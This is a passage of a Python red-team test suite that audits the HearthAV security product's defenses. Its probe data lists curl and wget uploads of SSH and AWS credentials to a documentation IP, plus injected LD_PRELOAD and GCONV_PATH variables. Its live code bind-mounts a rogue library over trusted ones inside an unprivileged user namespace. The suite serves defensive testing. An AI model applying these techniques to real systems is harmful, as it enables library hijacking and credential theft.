#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Suite — Law 5 Round 6 Final Generalization Sign-Off (Law5-R6).

Audits commit `cad21b9` (`research/quiet-shield-v1`) across Workstreams 1A-1E using
14 brand-new, unseen generalization probes (9 adversarial + 5 unseen benign twins,
100% benign synthetic fixtures per Law 7) across five live execution modalities:
  1. Host Python + Host Linux kernel probes (`RC-26` live unprivileged
     `CLONE_NEWUSER | CLONE_NEWNS` child processes — both plain and with a benign
     constructor `.so` bind-mounted over `/usr/lib/x86_64-linux-gnu/libgcc_s.so.1` —
     tested directly against `hearth_immune_ipc.is_verified_control_peer` and
     `self_identity.is_hearthav_process`, including differential same-ns vs child-ns
     causal tests and `SO_PEERCRED` `0 -> uid` translation; `RC-25` live unprivileged
     bind-mount over `desktop_dir/libhs_atlas.so`; `RC-16` boundary UIDs & `<60000`
     repo sweep; `RC-11` canary entropy; `RC-03` `0x103`; `RC-10` 3-manifest parity)
  2. Host Rust (`rustc 1.94.0`, offline cached `libc`) compiling verbatim live lines
     1-543 of `HearthAV/core/bins/hearthd/src/defenses.rs` in an ephemeral `/tmp`
     crate to execute `defenses::same_user_namespace()` and
     `defenses::is_verified_alerts_peer()` LIVE against real Host Linux
     `CLONE_NEWUSER | CLONE_NEWNS` child PIDs
  3. Host C11 harnesses compiled directly against live BPF/LSM sources
     (`sensor.bpf.c`, `self.bpf.c`)
  4. Air-gapped Linux 6.8 KVM guest execution via `vm_runner.py` (all 4 desktop `.so`
     `ctypes.CDLL` `/proc/self/maps` + `(dev, ino)` capture, `libhs_atlas.so evil.so`
     and `libhs_atlas.so\\r` maps capture, full `1B` cross-process thaw sync + replay +
     tamper + restart-dup + `0555` RO-parent `.zshrc` healing & symlink/hardlink
     rejections, `1C` 6-case `AF_UNIX SOCK_SEQPACKET` `send_wall_cue_ipc` matrix,
     `1E` CLI `--no-sysctl` + custom sysctl preservation + `ptrace` `rc=0`)
  5. Ephemeral offline Docker (`hearthav-lab:phase3`, `/repo:ro`, `--network none`,
     non-root `-u uid:gid`) compiled Rust tests against live `hearthd::defenses`,
     `hearthd::wall::Wall::apply_mesh_cue`, `hearth_ipc::Listener::request_verified`
     <-> live Python `hearth_mesh.send_wall_cue_ipc()`, `hearth-wall`, and `hearth-abi`

Strictly READ-ONLY on `HearthAV/` and `install-hearthav.sh`. Programmatically asserts
`0` SHA-256 overlap with ALL 352 prior items (`240` `qs_master_corpus.json` + `32`
`rt_law4_report.json` + `26` `rt_law5_report.json` + `20` `rt_law5_r3_report.json` +
`18` `rt_law5_r4_report.json` + `16` `rt_law5_r5_report.json`) and `0` internal
duplicates.
"""

from __future__ import annotations

import argparse
import ctypes
import hashlib
import hmac as _hmac
import importlib.util
import json
import os
from pathlib import Path
import re
import shutil
import socket
import sqlite3
import struct
import subprocess
import sys

sys.dont_write_bytecode = True

import tempfile
import threading
import time
from types import SimpleNamespace
from typing import Any
import uuid

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTH_ROOT = REPO_ROOT / "HearthAV"
MASTER_CORPUS_PATH = REPO_ROOT / "research/quiet_shield_v1/corpus/qs_master_corpus.json"
LAW4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law4_report.json"
LAW5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_report.json"
LAW5_R3_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r3_report.json"
LAW5_R4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r4_report.json"
LAW5_R5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r5_report.json"
DEFAULT_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r6_report.json"
AUDITED_COMMIT = "cad21b9"

SRC_DIRS = [
    HEARTH_ROOT / "src/audit_policy",
    HEARTH_ROOT / "src/monitoring",
    HEARTH_ROOT / "src/immune",
    HEARTH_ROOT / "src/hearthshell",
    HEARTH_ROOT / "src/setup",
    HEARTH_ROOT / "src/scanning",
    HEARTH_ROOT / "src/desktop_ui",
    HEARTH_ROOT / "src/offline_rescue",
    HEARTH_ROOT / "src/unified_core",
    HEARTH_ROOT / "packaging",
]


def _add_hearth_paths() -> None:
    for d in SRC_DIRS:
        s = str(d)
        if d.is_dir() and s not in sys.path:
            sys.path.insert(0, s)


def _fnv1a64(data: bytes) -> int:
    h = 0xCBF29CE484222325
    for b in data:
        h ^= b
        h = (h * 0x0100000001B3) & 0xFFFFFFFFFFFFFFFF
    return 1 if h == 0 else h


def watch_ioc_key_v4(octets: tuple[int, int, int, int], port: int) -> int:
    """Exact mirror of `hearth_wall::watch_ioc_key` for IPv4 `(ip, port)`."""
    buf = bytes([4, *octets]) + int(port).to_bytes(2, "little")
    return _fnv1a64(buf)


# ---------------------------------------------------------------------------
# 14 Brand-New Law 5 R6 Generalization Probe Definitions + SHA-256 Proof (vs 352)
# ---------------------------------------------------------------------------
def _probe_def(
    pid: str,
    workstream: str,
    probe_type: str,
    category: str,
    kind: str,
    title: str,
    execution_env: str,
    payload: dict[str, Any],
    expected: dict[str, Any],
) -> dict[str, Any]:
    canonical = json.dumps(
        {"category": category, "kind": kind, "payload": payload, "expected": expected},
        sort_keys=True,
        separators=(",", ":"),
    )
    payload_only = json.dumps(payload, sort_keys=True, separators=(",", ":"))
    return {
        "id": pid,
        "workstream": workstream,
        "probe_type": probe_type,
        "category": category,
        "kind": kind,
        "title": title,
        "execution_env": execution_env,
        "payload": payload,
        "expected": expected,
        "sha256": hashlib.sha256(canonical.encode("utf-8")).hexdigest(),
        "payload_sha256": hashlib.sha256(payload_only.encode("utf-8")).hexdigest(),
    }


def build_probe_catalog() -> list[dict[str, Any]]:
    return [
        # --- Workstream 1A (4 probes: 3 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R6-1A-01", "1A", "adversarial", "L5R6_OZCR",
            "defenses_rc25_linux_makedev_libhs_atlas_bind_mount_dev_ino_and_malformed_dev_fail_closed",
            "Law 5 R6 1A (RC-25/RC-24/RC-20): linux_makedev(major,minor) bit-for-bit parity vs libc::makedev across 8 standard & extended pairs; live unprivileged CLONE_NEWUSER|CLONE_NEWNS bind-mount of 0o666 rogue .so over desktop_dir/libhs_atlas.so; Docker Rust mismatched ino, mismatched dev (major diff & minor diff), malformed hex dev (zz:01, 00), bad inode, empty maps, zero ino, hardlink nlink=2, whitespace-suffixed libhs_atlas.so evil.so, and CR-suffixed libhs_atlas.so\\r -> ALL rejected by maps_has_untrusted_exec_for()",
            "host_linux+kvm+docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-25/RC-24/RC-20",
                "target_lib": "~/.local/share/hearthav-desktop/libhs_atlas.so",
                "makedev_pairs": [
                    [0x00, 0x00],
                    [0xFC, 0x01],
                    [0x100, 0x100],
                    [0x1234, 0x5678],
                    [0xFFF, 0xFF],
                    [0x1000, 0x100],
                    [0xFFFFF, 0xFFFFF],
                    [0xFFFFFFFF, 0xFFFFFFFF],
                ],
                "malformed_dev_cases": ["zz:01", "00", "bad_inode", "empty_maps"],
                "fs_and_maps_attacks": [
                    "live_host_bind_mount_libhs_atlas",
                    "mismatched_ino",
                    "mismatched_dev_major",
                    "mismatched_dev_minor",
                    "zero_ino",
                    "hardlink_nlink_2",
                    "whitespace_libhs_atlas_evil_so",
                    "cr_suffix_libhs_atlas",
                ],
            },
            {
                "makedev_8_of_8_exact": True,
                "rc25_core_all_rejected": True,
                "malformed_maps_fail_closed": True,
            },
        ),
        _probe_def(
            "L5R6-1A-02", "1A", "adversarial", "L5R6_OZCR",
            "peer_verifiers_rc26_live_clone_newuser_ns_user_across_rust_immune_and_self_identity",
            "Law 5 R6 1A (RC-26): Live unprivileged CLONE_NEWUSER|CLONE_NEWNS child processes (plain + live benign constructor .so bind-mounted over /usr/lib/x86_64-linux-gnu/libgcc_s.so.1 + AF_UNIX SO_PEERCRED 0->uid check + differential same-ns vs child-ns causal check) MUST be rejected by ALL THREE live peer verifiers: compiled Host Rust defenses::same_user_namespace() & is_verified_alerts_peer(), live Python hearth_immune_ipc.is_verified_control_peer(), and live Python self_identity.is_hearthav_process()",
            "host_linux+host_rust+host_py",
            {
                "round": "Law5-R6",
                "target_rc": "RC-26",
                "target_dso": "/usr/lib/x86_64-linux-gnu/libgcc_s.so.1",
                "verifiers": [
                    "rust_defenses_same_user_namespace",
                    "rust_defenses_is_verified_alerts_peer",
                    "python_hearth_immune_ipc_is_verified_control_peer",
                    "python_self_identity_is_hearthav_process",
                ],
                "checks": [
                    "plain_userns_child_rejected",
                    "usrlib_ctor_bind_mount_child_rejected",
                    "seqpacket_so_peercred_uid_not_zero",
                    "differential_same_ns_vs_child_ns_causal",
                ],
            },
            {
                "rust_same_ns_self_true_and_children_false": True,
                "python_immune_control_peer_rejected": True,
                "python_self_identity_rejected": True,
                "usrlib_ctor_bind_mount_rejected": True,
            },
        ),
        _probe_def(
            "L5R6-1A-03", "1A", "adversarial", "L5R6_OZCR",
            "defenses_rc12_rc01_rc02_rc03_rc11_r6_full_regressions",
            "Law 5 R6 1A Regressions (RC-12/RC-01/RC-02/RC-03/RC-11): >64KiB environ fail-closed (65600B), 5 forbidden env vars rejected, TracerPid=4321 & missing rejected, 5-component symlink walk rejected, RC-01 non-isolated/desktop/NUL-padded rejected, RC-02 Mirage IPv6 2001:db8::90..95 init_window parity, RC-03 0x103 intact, RC-11 5x unique honey canaries",
            "host_py+docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-12/RC-01/RC-02/RC-03/RC-11",
                "environ_bytes": 65600,
                "env_vars": [
                    "GCONV_PATH=/tmp/r6_gc",
                    "GLIBC_TUNABLES=glibc.malloc.mxfast=0",
                    "HOSTALIASES=/tmp/r6_hosts",
                    "GETCONF_DIR=/tmp/r6_gcdir",
                    "LD_PRELOAD=/tmp/r6_ld.so",
                ],
                "tracer_pid": 4321,
                "mirage_ipv6_base": "2001:db8::90",
            },
            {
                "rc12_all_ok": True,
                "rc01_02_03_11_all_ok": True,
            },
        ),
        _probe_def(
            "L5R6-1A-04", "1A", "benign_twin", "L5R6_OZCR",
            "defenses_4_desktop_libs_live_dlopen_native_libffi_and_same_userns_self_r6",
            "Law 5 R6 1A Unseen Benign Twin (RC-25/RC-26/RC-20): Live KVM & Docker Rust libc::dlopen of all 4 real 0o644 nlink=1 HearthAV desktop libs with exact (dev,ino) match accepted (false), native /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anonymous r-xp libffi trampoline under None accepted (false), and same_user_namespace(self) == true across Host Rust, Docker Rust, and Python verifiers",
            "kvm+host_rust+docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-25/RC-26/RC-20",
                "twin": "r6_4_desktop_libs_dlopen_native_libffi_and_same_userns",
                "libs": ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"],
                "native_entries": ["/usr/bin/hearth-ctl", "libc.so.6", "[vdso]", "anonymous_r_xp_libffi"],
            },
            {
                "kvm_all_4_loaded_and_ino_matched": True,
                "docker_live_dlopen_all_4_accepted": True,
                "native_none_with_libffi_accepted": True,
                "same_userns_self_true": True,
            },
        ),

        # --- Workstream 1B (2 probes: 1 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R6-1B-01", "1B", "adversarial", "L5R6_KSIR",
            "immune_rc19_rc13_rc04_rc05_r6_kvm_thaw_replay_tamper_restart_dup_and_ro_parent",
            "Law 5 R6 1B (RC-19/RC-13/RC-04/RC-05): Live KVM eng1->eng2 cross-process thaw sync ONCE + eng2/eng3 replay blocked + unsynced restart-duplicate seq_k->seq_k+1 blocked + tamper fp/lineage/wrong_boot_id/unauth containment rejected + 3620s/-25s TTL & undo auth/0-strike & non-cgroup peer rejected + 0555 RO-parent symlink/hardlink/foreign-UID/TOCTOU rejected",
            "kvm",
            {
                "round": "Law5-R6",
                "target_rc": "RC-19/RC-13/RC-04/RC-05",
                "incident_id": "inc-r6-1",
                "restart_dup_incident": "inc-r6-2",
                "lineage_id": "lin-r6-alpha",
                "tamper_lineage_id": "lin-r6-spoof",
                "wrong_boot_id": "33333333-4444-4555-8666-777777777777",
                "bad_ttls_s": [3620, -25],
            },
            {
                "cross_proc_and_replay_ok": True,
                "restart_dup_blocked": True,
                "rc04_ok": True,
                "rc05_ok": True,
            },
        ),
        _probe_def(
            "L5R6-1B-02", "1B", "benign_twin", "L5R6_KSIR",
            "immune_benign_cross_proc_thaw_sync_undo_and_ro_zshrc_heal_r6",
            "Law 5 R6 1B Unseen Benign Twin (RC-19/RC-05): Live KVM legitimate eng1->eng2 thaw sync (unfrozen + callback), authenticated undo restoring autostart file, and 0555 RO-parent .zshrc clean healing",
            "kvm",
            {
                "round": "Law5-R6",
                "twin": "r6_cross_proc_thaw_sync_undo_ro_zshrc",
                "incident_id": "inc-r6-twin-1b",
                "rc_target": ".zshrc",
            },
            {
                "cross_proc_sync_ok": True,
                "auth_undo_ok": True,
                "ro_zshrc_healed": True,
            },
        ),

        # --- Workstream 1C (3 probes: 2 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R6-1C-01", "1C", "adversarial", "L5R6_MWER",
            "mesh_wall_cue_ipc_rc23_rc22_rc14_live_rust_econnreset_and_kvm_4_of_4_wall_r6",
            "Law 5 R6 1C (RC-23/RC-22/RC-14/RC-06): Live compiled Rust hearth_ipc::Listener::request_verified(|| Some(uid), is_verified_alerts_peer) ECONNRESET -> live Python send_wall_cue_ipc() False + KVM 6-case AF_UNIX SOCK_SEQPACKET server matrix (5 negative False, 4 clean b'ok' True) -> compiled Rust Wall::apply_mesh_cue() accepts & triggers 4/4 (including '203.0.113.91:443' & numeric target_peer)",
            "kvm+docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-23/RC-22/RC-14/RC-06",
                "reject_pid": 9104,
                "reject_lineage": 0xCAFE66,
                "scrutiny_pid": 7410,
                "scrutiny_lineage": 0xE00E01,
                "hold_pid": 7411,
                "hold_lineage": 0xE00E02,
                "numeric_ioc_ip": "198.51.100.61",
                "numeric_ioc_port": 8443,
                "string_ioc": "203.0.113.91:443",
            },
            {
                "rust_econnreset_py_false": True,
                "kvm_5_neg_false_and_4_ok_true": True,
                "rust_wall_4_of_4_enforced": True,
            },
        ),
        _probe_def(
            "L5R6-1C-02", "1C", "adversarial", "L5R6_MWER",
            "wall_rc15_rc06_curl_wget_cred_exfil_3m_10m_r6",
            "Law 5 R6 1C (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — verified /usr/bin/curl & /usr/bin/wget reading credentials + 3 MiB & 10 MiB HTTPS:443 exfil to 198.51.100.77 hit Some(Sever) (4/4), and upstream backup exclusion test passes",
            "docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-15/RC-06",
                "cases": [
                    {"bin": "/usr/bin/curl", "cred": "~/.ssh/id_ed25519", "mib": 3.0},
                    {"bin": "/usr/bin/curl", "cred": "~/.aws/credentials", "mib": 10.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.ssh/id_ed25519", "mib": 3.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.aws/credentials", "mib": 10.0},
                ],
                "dst_ip": "198.51.100.77",
                "dst_port": 443,
            },
            {
                "all_4_sever": True,
                "upstream_backup_test_passes": True,
            },
        ),
        _probe_def(
            "L5R6-1C-03", "1C", "benign_twin", "L5R6_MWER",
            "wall_rc15_benign_8_apps_zero_fp_r6",
            "Law 5 R6 1C Unseen Benign Twin (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — benign non-cred 5 MiB curl/wget uploads -> None/None, plus rsync/firefox/ssh/openvpn/cargo/git -> 6/6 None (0 FP across all 8 benign apps)",
            "docker_rust",
            {
                "round": "Law5-R6",
                "twin": "r6_benign_curl_wget_5m_other_plus_6_apps",
                "binaries": [
                    "/usr/bin/curl",
                    "/usr/bin/wget",
                    "/usr/bin/rsync",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                    "/usr/sbin/openvpn",
                    "/usr/bin/cargo",
                    "/usr/bin/git",
                ],
                "upload_bytes": 5242880,
            },
            {
                "zero_false_positives_8_of_8": True,
            },
        ),

        # --- Workstream 1D (3 probes: 2 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R6-1D-01", "1D", "adversarial", "L5R6_TKCR",
            "uid_boundary_60000_65533_full_stack_r6",
            "Law 5 R6 1D (RC-16/RC-07): installer.account(), guard.CORE_UID, and Rust ABI->Wall->Responses accept 6/6 [60000,60001,61500,63333,65500,65533] & reject 4/4 [0,999,65534,65535]; 0 residual <60000 UID checks",
            "host_py+docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-16/RC-07",
                "accept_uids": [60000, 60001, 61500, 63333, 65500, 65533],
                "reject_uids": [0, 999, 65534, 65535],
            },
            {
                "installer_6_and_4": True,
                "guard_6_and_4": True,
                "rust_6_and_4": True,
                "zero_residual_lt_60000": True,
            },
        ),
        _probe_def(
            "L5R6-1D-02", "1D", "adversarial", "L5R6_TKCR",
            "uid_storm_attackers_c11_sensor_self_bpf_and_covert_af_r6",
            "Law 5 R6 1D (RC-17/RC-08/RC-09): Under 12-eq & 90-rot UidStorm(1000), self.loss==false and /tmp/r6_storm_exfil + python3 + cred-curl hit Some(Sever) (6/6); live Host C11 real 3-arg sensor.bpf.c & self.bpf.c + Rust covert AF_PACKET/AF_VSOCK/AF_XDP proto==0 (3/3) hold",
            "host_c11+docker_rust",
            {
                "round": "Law5-R6",
                "target_rc": "RC-17/RC-08/RC-09",
                "storms": [12, 90],
                "attackers": ["/tmp/r6_storm_exfil", "/usr/bin/python3", "/usr/bin/curl+cred"],
                "dst_ip": "198.51.100.116",
            },
            {
                "storm_attackers_sever_loss_false": True,
                "sensor_and_self_c11_ok": True,
                "covert_af_3_of_3": True,
            },
        ),
        _probe_def(
            "L5R6-1D-03", "1D", "benign_twin", "L5R6_TKCR",
            "uid_storm_6_benign_twins_zero_collateral_r6",
            "Law 5 R6 1D Unseen Benign Twin (RC-17): Under 12-eq & 90-rot UidStorm(1000), rsync, borg, thunderbird, git, firefox, and ssh ALL get None (0/12 collateral alerts)",
            "docker_rust",
            {
                "round": "Law5-R6",
                "twin": "r6_six_benign_apps_under_uid_storm_12_90",
                "apps": [
                    "/usr/bin/rsync",
                    "/usr/bin/borg",
                    "/usr/bin/thunderbird",
                    "/usr/bin/git",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                ],
                "storms": [12, 90],
            },
            {
                "collateral_severs": 0,
            },
        ),

        # --- Workstream 1E (2 probes: 1 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R6-1E-01", "1E", "adversarial", "L5R6_QSDP",
            "setup_desktop_cli_no_sysctl_and_custom_sysctl_preservation_r6_kvm",
            "Law 5 R6 1E (RC-21/RC-18): Live KVM setup_desktop.py --quiet-shield --no-sysctl --check parses cleanly, --help documents --no-sysctl, apply_quiet_shield_args & admin_core thread quiet_shield_sysctl faithfully; custom non-managed sysctl preserved across setup_core install/remove & install-hearthav.sh --no-sysctl guard; managed & legacy Phase-1 handled; symlink/hardlink rejected",
            "kvm",
            {
                "round": "Law5-R6",
                "target_rc": "RC-21/RC-18",
                "cli_args": ["--quiet-shield", "--no-sysctl", "--check"],
                "custom_header": "# Site admin sysctl policy R6 — preserve verbatim",
            },
            {
                "rc21_cli_and_plan_ok": True,
                "rc18_custom_preserved_and_links_rejected": True,
            },
        ),
        _probe_def(
            "L5R6-1E-02", "1E", "benign_twin", "L5R6_QSDP",
            "quiet_shield_kvm_ptrace_balanced_upgrade_and_3_manifest_parity_r6",
            "Law 5 R6 1E Unseen Benign Twin (RC-10/RC-21): Live KVM unprivileged parent-child ptrace(PTRACE_ATTACH) rc=0 under yama.ptrace_scope=1, userns_safe=True, fresh Balanced & upgrade opt-out preservation, and 3-manifest sysctl byte parity",
            "host_py+kvm",
            {
                "round": "Law5-R6",
                "twin": "r6_ptrace_balanced_optouts_3_manifests",
                "expected_ptrace_rc": 0,
            },
            {
                "ptrace_rc_0": True,
                "fresh_and_upgrade_ok": True,
                "all_3_manifests_match": True,
            },
        ),
    ]


def verify_zero_sha256_overlap_352(probes: list[dict[str, Any]]) -> tuple[int, int]:
    """Fail loudly if ANY Law 5 R6 probe overlaps ALL 352 prior items (240+32+26+20+18+16) or duplicates internally."""
    master_data = json.loads(MASTER_CORPUS_PATH.read_text(encoding="utf-8"))
    master_items = master_data["items"] if isinstance(master_data, dict) else master_data
    law4_items = json.loads(LAW4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_items = json.loads(LAW5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r3_items = json.loads(LAW5_R3_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r4_items = json.loads(LAW5_R4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r5_items = json.loads(LAW5_R5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]

    all_prior = (
        list(master_items)
        + list(law4_items)
        + list(law5_items)
        + list(law5_r3_items)
        + list(law5_r4_items)
        + list(law5_r5_items)
    )
    prior_total = len(all_prior)
    if prior_total != 352:
        raise RuntimeError(f"Expected 352 prior items (240+32+26+20+18+16), got {prior_total}")

    prior_hashes: set[str] = set()
    for it in all_prior:
        if "sha256" in it:
            prior_hashes.add(str(it["sha256"]).lower())
        if "payload_sha256" in it:
            prior_hashes.add(str(it["payload_sha256"]).lower())
        p_raw = json.dumps(it.get("payload", {}), sort_keys=True, separators=(",", ":"))
        prior_hashes.add(hashlib.sha256(p_raw.encode("utf-8")).hexdigest().lower())

    seen_full: set[str] = set()
    seen_payload: set[str] = set()
    overlap = 0
    for p in probes:
        h1 = p["sha256"].lower()
        h2 = p["payload_sha256"].lower()
        if h1 in prior_hashes or h2 in prior_hashes:
            overlap += 1
        if h1 in seen_full or h2 in seen_payload:
            raise RuntimeError(f"Internal duplicate Law 5 R6 probe hash for {p['id']}")
        seen_full.add(h1)
        seen_payload.add(h2)
    if overlap > 0:
        raise RuntimeError(f"FATAL: {overlap} SHA-256 overlap(s) with prior 352 items!")
    return overlap, prior_total


# ---------------------------------------------------------------------------
# Modality 1 & 2: Host Python + Host Linux UserNS + Live Compiled Host Rust
# ---------------------------------------------------------------------------
def _find_host_cargo_and_libc() -> tuple[Path, Path]:
    cargo_bin = Path.home() / ".rustup/toolchains/stable-x86_64-unknown-linux-gnu/bin/cargo"
    if not cargo_bin.is_file():
        found = shutil.which("cargo")
        if not found:
            raise RuntimeError("Host cargo toolchain not found")
        cargo_bin = Path(found)
    libc_matches = sorted((Path.home() / ".cargo/registry/src").glob("*/libc-*"))
    if not libc_matches:
        raise RuntimeError("Offline cached libc crate not found in ~/.cargo/registry/src")
    return cargo_bin, libc_matches[-1]


def _build_host_rust_defenses_bin(work_dir: Path) -> Path:
    """Compile verbatim lines 1..type Row of live defenses.rs into a Host Linux binary (read-only on HearthAV/)."""
    cargo_bin, libc_dir = _find_host_cargo_and_libc()
    defenses_full = (HEARTH_ROOT / "core/bins/hearthd/src/defenses.rs").read_text(encoding="utf-8")
    cutoff = defenses_full.index("type Row = ")
    defenses_head = defenses_full[:cutoff]

    src_dir = work_dir / "src"
    src_dir.mkdir(parents=True, exist_ok=True)
    (work_dir / "Cargo.toml").write_text(
        "[package]\n"
        'name = "l5r6_host_defenses"\n'
        'version = "0.1.0"\n'
        'edition = "2021"\n\n'
        "[dependencies]\n"
        f'libc = {{ path = "{libc_dir}" }}\n',
        encoding="utf-8",
    )
    host_helper = r'''
pub fn r6_same_user_namespace(pid: u32) -> bool {
    same_user_namespace(pid)
}
pub fn r6_is_verified_alerts_peer(pid: u32, uid: u32) -> bool {
    is_verified_alerts_peer(pid, uid)
}
pub fn r6_maps_has_untrusted_exec_for(raw: &[u8], desktop_dir: Option<(&str, u32, bool)>) -> bool {
    maps_has_untrusted_exec_for(raw, desktop_dir)
}
'''
    (src_dir / "defenses.rs").write_text(defenses_head + "\n" + host_helper, encoding="utf-8")
    (src_dir / "main.rs").write_text(
        r'''use std::fs;
use std::io::Read;
use std::os::unix::fs::MetadataExt;
use std::path::Path;

mod defenses;

fn main() {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        eprintln!("usage: bin <plain_child_pid> <ctor_child_pid> [desktop_dir desktop_maps_file]");
        std::process::exit(2);
    }
    let plain_pid: u32 = args[1].parse().expect("plain_pid");
    let ctor_pid: u32 = args[2].parse().expect("ctor_pid");
    let uid = unsafe { libc::getuid() };
    let self_pid = std::process::id();

    let self_same_ns = defenses::r6_same_user_namespace(self_pid);
    let plain_same_ns = defenses::r6_same_user_namespace(plain_pid);
    let plain_verified = defenses::r6_is_verified_alerts_peer(plain_pid, uid);
    let ctor_same_ns = defenses::r6_same_user_namespace(ctor_pid);
    let ctor_verified = defenses::r6_is_verified_alerts_peer(ctor_pid, uid);

    let desk_bind_rejected = if args.len() >= 5 {
        let ddir = &args[3];
        let raw = fs::read(&args[4]).expect("read desktop bind maps");
        defenses::r6_maps_has_untrusted_exec_for(&raw, Some((ddir.as_str(), uid, true)))
    } else {
        false
    };

    println!(
        "{{\"self_pid\":{},\"uid\":{},\"self_same_ns\":{},\"plain_same_ns\":{},\"plain_verified\":{},\"ctor_same_ns\":{},\"ctor_verified\":{},\"desk_bind_rejected\":{}}}",
        self_pid, uid, self_same_ns, plain_same_ns, plain_verified, ctor_same_ns, ctor_verified, desk_bind_rejected
    );
}
''',
        encoding="utf-8",
    )
    env = dict(os.environ)
    env["PATH"] = f"{cargo_bin.parent}:{env.get('PATH', '')}"
    env["CARGO_TARGET_DIR"] = str(work_dir / "target")
    proc = subprocess.run(
        [str(cargo_bin), "build", "--offline", "--quiet"],
        cwd=work_dir,
        env=env,
        capture_output=True,
        text=True,
        timeout=120,
    )
    if proc.returncode != 0:
        raise RuntimeError(f"Host Rust defenses build failed:\n{proc.stdout}\n{proc.stderr}")
    return work_dir / "target/debug/l5r6_host_defenses"


def run_host_linux_userns_and_peer_verifier_probes() -> dict[str, Any]:
    """Execute LIVE Host Linux CLONE_NEWUSER|CLONE_NEWNS attacks against ALL THREE peer verifiers + libhs_atlas.so."""
    _add_hearth_paths()
    import hearth_immune_ipc as hipc
    import self_identity as si

    res: dict[str, Any] = {}
    host_uid = os.getuid()
    parent_user_ns = os.readlink("/proc/self/ns/user")

    with tempfile.TemporaryDirectory(prefix="l5r6_host_rust_") as rust_td:
        host_rust_bin = _build_host_rust_defenses_bin(Path(rust_td))

        # 1. Live unprivileged bind-mount of 0o666 rogue .so over 0o644 nlink=1 desktop_dir/libhs_atlas.so (RC-25)
        with tempfile.TemporaryDirectory(prefix="l5r6_userns_atlas_") as td:
            td_path = Path(td)
            desk = td_path / ".local" / "share" / "hearthav-desktop"
            desk.mkdir(parents=True)
            good = desk / "libhs_atlas.so"
            evil = td_path / "rogue_atlas_0666.so"
            shutil.copy2(HEARTH_ROOT / "prebuilt/libhs_atlas.so", good)
            shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", evil)
            os.chmod(good, 0o644)
            os.chmod(evil, 0o666)
            good_st = os.lstat(good)
            evil_st = os.lstat(evil)

            atlas_child_code = f"""
import ctypes, os, sys, time
libc = ctypes.CDLL("libc.so.6", use_errno=True)
uid, gid = os.getuid(), os.getgid()
if libc.unshare(0x10000000 | 0x00020000) != 0:
    print("ERR_UNSHARE", ctypes.get_errno(), flush=True); sys.exit(2)
open("/proc/self/setgroups", "w").write("deny")
open("/proc/self/uid_map", "w").write(f"0 {{uid}} 1\\n")
open("/proc/self/gid_map", "w").write(f"0 {{gid}} 1\\n")
if libc.mount(b"{evil}", b"{good}", None, 4096, None) != 0:
    print("ERR_MOUNT", ctypes.get_errno(), flush=True); sys.exit(3)
_h = ctypes.CDLL("{good}")
print("READY_ATLAS", flush=True)
time.sleep(15)
"""
            p_atlas = subprocess.Popen(
                [sys.executable, "-B", "-c", atlas_child_code],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
            )
            try:
                assert p_atlas.stdout is not None
                first = p_atlas.stdout.readline().strip()
                if first != "READY_ATLAS":
                    err = p_atlas.stderr.read() if p_atlas.stderr else ""
                    raise RuntimeError(f"Host userns libhs_atlas bind-mount failed: {first!r} {err!r}")
                maps_atlas = Path(f"/proc/{p_atlas.pid}/maps").read_text(encoding="utf-8", errors="ignore")
                raw_rx_atlas = [
                    ln for ln in maps_atlas.splitlines()
                    if str(good) in ln and len(ln.split()) >= 6 and "x" in ln.split()[1]
                ]
                norm_rx_atlas = [ln.replace(str(desk), "__DESKTOP_DIR__") for ln in raw_rx_atlas]
                atlas_maps_file = td_path / "live_atlas_rx.maps"
                atlas_maps_file.write_text("\n".join(raw_rx_atlas) + "\n", encoding="utf-8")
                atlas_child_ns = os.readlink(f"/proc/{p_atlas.pid}/ns/user")
                res["atlas_bind"] = {
                    "target_lib": "libhs_atlas.so",
                    "good_ino": int(good_st.st_ino),
                    "evil_ino": int(evil_st.st_ino),
                    "rx_lines": norm_rx_atlas,
                    "contains_deleted": any("(deleted)" in ln for ln in norm_rx_atlas),
                    "parent_user_ns": parent_user_ns,
                    "child_user_ns": atlas_child_ns,
                    "user_ns_differs": parent_user_ns != atlas_child_ns,
                }

                # 2. Live unprivileged bind-mount of 0o666 benign constructor .so over /usr/lib/.../libgcc_s.so.1 (RC-26)
                target_dso = "/usr/lib/x86_64-linux-gnu/libgcc_s.so.1"
                if not Path(target_dso).exists():
                    target_dso = "/lib/x86_64-linux-gnu/libgcc_s.so.1"
                host_dso_st = os.stat(target_dso)

                c_src = td_path / "r6_benign_ctor.c"
                ctor_so = td_path / "r6_benign_ctor.so"
                c_src.write_text(
                    '#include <stdio.h>\n'
